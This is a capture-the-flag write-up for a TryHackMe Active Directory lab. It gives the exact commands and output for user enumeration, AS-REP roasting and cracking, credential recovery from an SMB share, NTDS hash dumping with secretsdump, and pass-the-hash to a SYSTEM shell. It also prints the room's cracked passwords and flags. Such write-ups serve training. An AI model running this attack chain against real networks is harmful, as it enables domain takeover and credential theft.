# TRYHACKME_ATTACKTIVE_DIRECTORY
# TryHackMe — Attacktive Directory: Complete Lab Report

## Overview

| Field | Value |
|---|---|
| **Room** | Attacktive Directory |
| **Platform** | TryHackMe |
| **Target** | `10.48.151.48` (Domain Controller) |
| **Domain** | `spookysec.local` |
| **NetBIOS Domain** | `THM-AD` |
| **Goal** | Domain Admin compromise |
| **Difficulty** | Medium |

This report documents the complete walkthrough of the **Attacktive Directory** room. Every step is explained with the exact command used, the output observed, and the reasoning behind it. The report is structured for easy reading and reproduction — suitable for GitHub upload.

---

## 1. Lab Setup

### Tools Required

| Tool | Purpose | Installation |
|---|---|---|
| **Nmap** | Port scanning | Pre-installed on Kali |
| **Kerbrute** | User enumeration | `wget` from GitHub releases |
| **Impacket** | GetNPUsers, GetUserSPNs, secretsdump, psexec | `pipx install impacket` |
| **BloodHound + Neo4j** | AD visualization | `sudo apt install bloodhound neo4j` |
| **John the Ripper** | Hash cracking | Pre-installed |
| **smbclient** | SMB enumeration | Pre-installed |
| **Evil-WinRM** | WinRM shell | Pre-installed |

### Environment

- **Attacker:** Kali Linux
- **Target:** `10.48.151.48` (Domain Controller)
- **Domain:** `spookysec.local`
- **NetBIOS Domain:** `THM-AD`

### Working Directory

```bash
mkdir ~/Attactive && cd ~/Attactive
```

All outputs were saved to `~/Attactive/` for documentation.

---

## 2. Enumeration

### 2.1 Nmap Scan

**Command:**

```bash
nmap -sV -sC -p- 10.48.151.48 -oA nmap_scan
```

**What this does:** `-sV` detects service versions, `-sC` runs default scripts, `-p-` scans all 65535 ports, and `-oA` saves output in three formats (`.nmap`, `.xml`, `.gnmap`).

**Findings:**

| Port | Service | Importance |
|---|---|---|
| 88 | Kerberos | AD authentication |
| 389/636 | LDAP | Directory services |
| 445 | SMB | File sharing |
| 3389 | RDP | Remote desktop |
| 5985 | WinRM | Evil-WinRM access |

**Domain:** `spookysec.local`

**Reasoning:** The presence of Kerberos (88), LDAP (389), and SMB (445) confirms this is a Domain Controller. The domain name is extracted from the scan output. Nmap cannot enumerate everything — additional tools are needed for user enumeration.

### 2.2 `/etc/hosts` Configuration

**Command:**

```bash
echo "10.48.151.48 spookysec.local" | sudo tee -a /etc/hosts
```

**What this does:** Adds a static entry mapping the domain name to the target IP. This ensures name resolution works for domain-based commands.

### 2.3 NetBIOS Domain Name

**Command:**

```bash
enum4linux -a 10.48.151.48 | tee enum4linux_output.txt
```

**What this does:** `enum4linux` enumerates SMB and NetBIOS information — users, groups, shares, and domain details.

**Finding:** `Domain Name: THM-AD`

**Reasoning:** The NetBIOS domain name (`THM-AD`) is required for Kerberos operations. The `-a` flag enables all enumeration options.

---

## 3. User Enumeration (Kerbrute)

### 3.1 Userlist Download

**Command:**

```bash
wget https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/userlist.txt -O ~/Attactive/userlist.txt
```

**What this does:** Downloads a modified userlist provided by the room. This is used instead of full brute-forcing to speed up enumeration and avoid account lockouts.

**Reasoning:** The room provides a modified userlist and password list to cut down enumeration time. Direct credential brute-forcing is **not recommended** due to account lockout policies.

### 3.2 Kerbrute User Enumeration

**Command:**

```bash
kerbrute userenum --dc 10.48.151.48 -d spookysec.local userlist.txt | tee kerbrute_users.txt
```

**What this does:** Kerbrute sends Kerberos pre-authentication requests for each username in the list. If the username exists, the Domain Controller responds differently (valid username) than for non-existent usernames.

**Valid Usernames Found:**

```
james@spookysec.local
svc-admin@spookysec.local
robin@spookysec.local
darkstar@spookysec.local
administrator@spookysec.local
backup@spookysec.local
paradox@spookysec.local
ori@spookysec.local
```

**Notable Accounts (jump out):**

| Account | Why Notable |
|---|---|
| **`svc-admin`** | Service account — high privileges |
| **`backup`** | Backup account — special AD permissions |

**Reasoning:** The service account (`svc-admin`) and backup account (`backup`) are the most interesting because they typically hold elevated privileges. `svc-admin` is a service account — these accounts often have high privileges and are common targets. `backup` is the Domain Controller backup account — it has a unique permission that syncs all AD changes (including password hashes) to this account.

### 3.3 Clean Username List

**Command:**

```bash
grep "VALID USERNAME" kerbrute_users.txt | awk '{print $NF}' | cut -d'@' -f1 | sort -u > valid_users.txt
```

**What this does:** Extracts clean usernames from the Kerbrute output. `grep` filters only valid username lines, `awk` extracts the last column (the full username with domain), `cut -d'@' -f1` removes the domain suffix, and `sort -u` removes duplicates.

**Reasoning:** Impacket tools require a clean username list without timestamps, brackets, or domain suffixes.

---

## 4. AS-REP Roasting

### 4.1 Query AS-REP Vulnerable Accounts

**Command:**

```bash
GetNPUsers.py spookysec.local/ -dc-ip 10.48.151.48 -no-pass -usersfile valid_users.txt | tee asrep_hashes.txt
```

**What this does:** `GetNPUsers.py` queries the Key Distribution Center (KDC) for accounts with `UF_DONT_REQUIRE_PREAUTH` set. These accounts allow Kerberos ticket requests without pre-authentication, exposing password hashes.

**Findings:**

- Most accounts return: `doesn't have UF_DONT_REQUIRE_PREAUTH set` (protected)
- **`svc-admin`** returns a hash:

```
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:fe3247b22bce7cf50680923a19c319bb$...
```

**Reasoning:** AS-REP Roasting exploits accounts with `UF_DONT_REQUIRE_PREAUTH` set. These accounts allow ticket requests without pre-authentication, exposing password hashes. Only `svc-admin` is vulnerable — all other accounts are protected.

### 4.2 Crack the Hash (John the Ripper)

**Command:**

```bash
john --wordlist=passwordlist.txt asrep_hashes.txt | tee john_output.txt
```

**What this does:** John the Ripper performs a dictionary attack on the AS-REP hash using the modified password list.

**Finding:**

```
management2005   ($krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL)
```

**Credentials obtained:**

```
svc-admin : management2005
```

**Reasoning:** The cracked password gives valid domain credentials for `svc-admin`. This account can now be used for SMB enumeration and further attacks.

---

## 5. SMB Enumeration

### 5.1 List SMB Shares

**Command:**

```bash
smbclient -L //10.48.151.48/ -U 'svc-admin%management2005' | tee smb_shares.txt
```

**What this does:** Lists all SMB shares on the target using the cracked `svc-admin` credentials. The `-U` option specifies the username and password in `user%password` format.

**Findings — 6 Remote Shares:**

| Share | Type | Comment |
|---|---|---|
| `ADMIN$` | Disk | Remote Admin |
| `backup` | Disk | — |
| `C$` | Disk | Default share |
| `IPC$` | IPC | Remote IPC |
| `NETLOGON` | Disk | Logon server share |
| `SYSVOL` | Disk | Logon server share |

**Reasoning:** The `backup` share stands out as a non-standard share. The room description says "one particular share that contains a text file" — this is the `backup` share.

### 5.2 Access the `backup` Share

**Command:**

```bash
smbclient //10.48.151.48/backup -U 'svc-admin%management2005'
```

**What this does:** Connects to the `backup` share interactively.

**Finding:**

```
backup_credentials.txt    A    48    Sun Apr 5 00:38:53 2020
```

**Reasoning:** The `backup` share contains a text file with credentials. This is the share referenced in the room description.

### 5.3 Download and Decode Credentials

**Command:**

```bash
get backup_credentials.txt
exit
cat backup_credentials.txt
```

**Output (Base64 encoded):**

```
YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw
```

**Decode:**

```bash
echo 'YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw' | base64 -d
```

**Output:**

```
backup@spookysec.local:backup2517860
```

**Credentials obtained:**

```
backup : backup2517860
```

**Reasoning:** The file is Base64-encoded (not a hash). Base64 is an encoding method, not encryption — it can be trivially decoded. The decoded string reveals the `backup` account credentials. The `backup` account is the Domain Controller backup account — it has a unique permission that syncs all AD changes (including password hashes) to this account.

---

## 6. Secretsdump — NTDS.DIT Extraction

### 6.1 Dump All Hashes

**Command:**

```bash
secretsdump.py spookysec.local/backup:backup2517860@10.48.151.48 | tee secretsdump_output.txt
```

**What this does:** `secretsdump.py` uses the `backup` account credentials to dump the NTDS.DIT database (Active Directory's database) and extract all password hashes.

**Method used:** `DRSUAPI` (Directory Replication Service Remote Protocol)

**Reasoning:** The `backup` account has the special permission to sync all AD changes. `secretsdump.py` uses the DRSUAPI method (AD's natural replication protocol) to dump the NTDS.DIT database. This extracts all password hashes (including Administrator).

### 6.2 Administrator Hash

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
```

| Field | Value |
|---|---|
| **Username** | `Administrator` |
| **RID** | `500` |
| **LM hash** | `aad3b435b51404eeaad3b435b51404ee` (empty) |
| **NT hash** | `0e0363213e37b94221497260b0bcb4fc` |

**Reasoning:** The NT hash is the main credential for Pass-the-Hash. The LM hash is empty (LM disabled). The format is `username:RID:LM_hash:NT_hash:::`.

---

## 7. Pass-the-Hash — Domain Admin Access

### 7.1 psexec.py

**Command:**

```bash
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc Administrator@10.48.151.48
```

**What this does:** `psexec.py` uses the NT hash to authenticate as Administrator without the password. It uploads a service binary via SMB, creates a service, starts it, and relays input/output via a named pipe — resulting in a SYSTEM shell.

**Result:** `nt authority\system` shell

**Reasoning:** Pass-the-Hash uses the NT hash to authenticate without the password. The `-hashes` option specifies the LM:NT hash pair. The LM hash is empty (use `aad3b435b51404eeaad3b435b51404ee` as placeholder).

### 7.2 Evil-WinRM (Alternative)

**Command:**

```bash
evil-winrm -i 10.48.151.48 -u Administrator -H 0e0363213e37b94221497260b0bcb4fc
```

**Option for hash:** `-H` (or `--hash`)

**What this does:** Evil-WinRM provides a PowerShell shell over WinRM (port 5985). The `-H` option allows Pass-the-Hash authentication.

**Reasoning:** Evil-WinRM is the preferred method for Administrator flag retrieval per the room description ("Administrator via Evil-WinRM").

---

## 8. Flags

### 8.1 Flag Locations

| User | Flag Path | Flag |
|---|---|---|
| **svc-admin** | `C:\Users\svc-admin\Desktop\user.txt.txt` | `TryHackMe{K3rb3r0s_Pr3_4uth}` |
| **backup** | `C:\Users\backup\Desktop\PrivEsc.txt` | `TryHackMe{B4ckM3UpSc0tty!}` |
| **Administrator** | `C:\Users\Administrator\Desktop\root.txt` | `TryHackMe{4ctiveD1rectoryM4st3r}` |

### 8.2 Commands to Retrieve Flags

```powershell
type C:\Users\svc-admin\Desktop\user.txt.txt
type C:\Users\backup\Desktop\PrivEsc.txt
type C:\Users\Administrator\Desktop\root.txt
```

**What this does:** The `type` command (Windows equivalent of `cat`) reads the file contents. Flags are stored on each user's Desktop.

**Reasoning:** The `backup` flag file is named `PrivEsc.txt` (not `user.txt`). The `svc-admin` flag file has a double `.txt.txt` extension. The Administrator flag is `root.txt`.

---

## 9. Attack Chain Summary

```
Nmap Scan (ports, domain)
   ↓
Kerbrute (user enumeration)
   ↓
AS-REP Roasting (svc-admin hash)
   ↓
John the Ripper (crack: management2005)
   ↓
SMB Enumeration (backup share)
   ↓
Base64 Decode (backup:backup2517860)
   ↓
Secretsdump (Administrator NT hash)
   ↓
Pass-the-Hash (psexec.py / Evil-WinRM)
   ↓
Domain Admin Shell (nt authority\system)
   ↓
Flags Retrieved 🎉
```

---

## 10. Key Takeaways

| Concept | Lesson |
|---|---|
| **Kerbrute** | Enumerates valid AD usernames via Kerberos pre-authentication |
| **AS-REP Roasting** | Exploits accounts without pre-authentication (`UF_DONT_REQUIRE_PREAUTH`) |
| **Base64** | Encoding, not encryption — always decode |
| **Backup Account** | Has special permission to sync all AD changes |
| **DRSUAPI** | AD replication protocol used for NTDS.DIT dump |
| **Pass-the-Hash** | Authenticate with NT hash — no password needed |
| **Evil-WinRM `-H`** | Option for Pass-the-Hash authentication |
| **Account Lockout** | Avoid direct brute-forcing — use modified wordlists |

---

## 11. Files Generated

| File | Content |
|---|---|
| `nmap_scan.nmap/.xml/.gnmap` | Nmap scan results |
| `enum4linux_output.txt` | NetBIOS enumeration |
| `kerbrute_users.txt` | Valid usernames |
| `valid_users.txt` | Clean username list |
| `asrep_hashes.txt` | AS-REP hashes |
| `john_output.txt` | Cracked passwords |
| `smb_shares.txt` | SMB share list |
| `backup_credentials.txt` | Base64-encoded credentials |
| `secretsdump_output.txt` | All AD hashes |
| `evilwinrm_output.txt` | Evil-WinRM shell output |

---

## 12. References

- **TryHackMe:** Attacktive Directory room
- **Impacket:** https://github.com/SecureAuthCorp/impacket
- **Kerbrute:** https://github.com/ropnop/kerbrute
- **Evil-WinRM:** https://github.com/Hackplayers/evil-winrm
- **GTFObins:** https://gtfobins.github.io/

---

**Report Prepared By:** Aadhibabu
**Date:** December 2026
**Room:** TryHackMe — Attacktive Directory
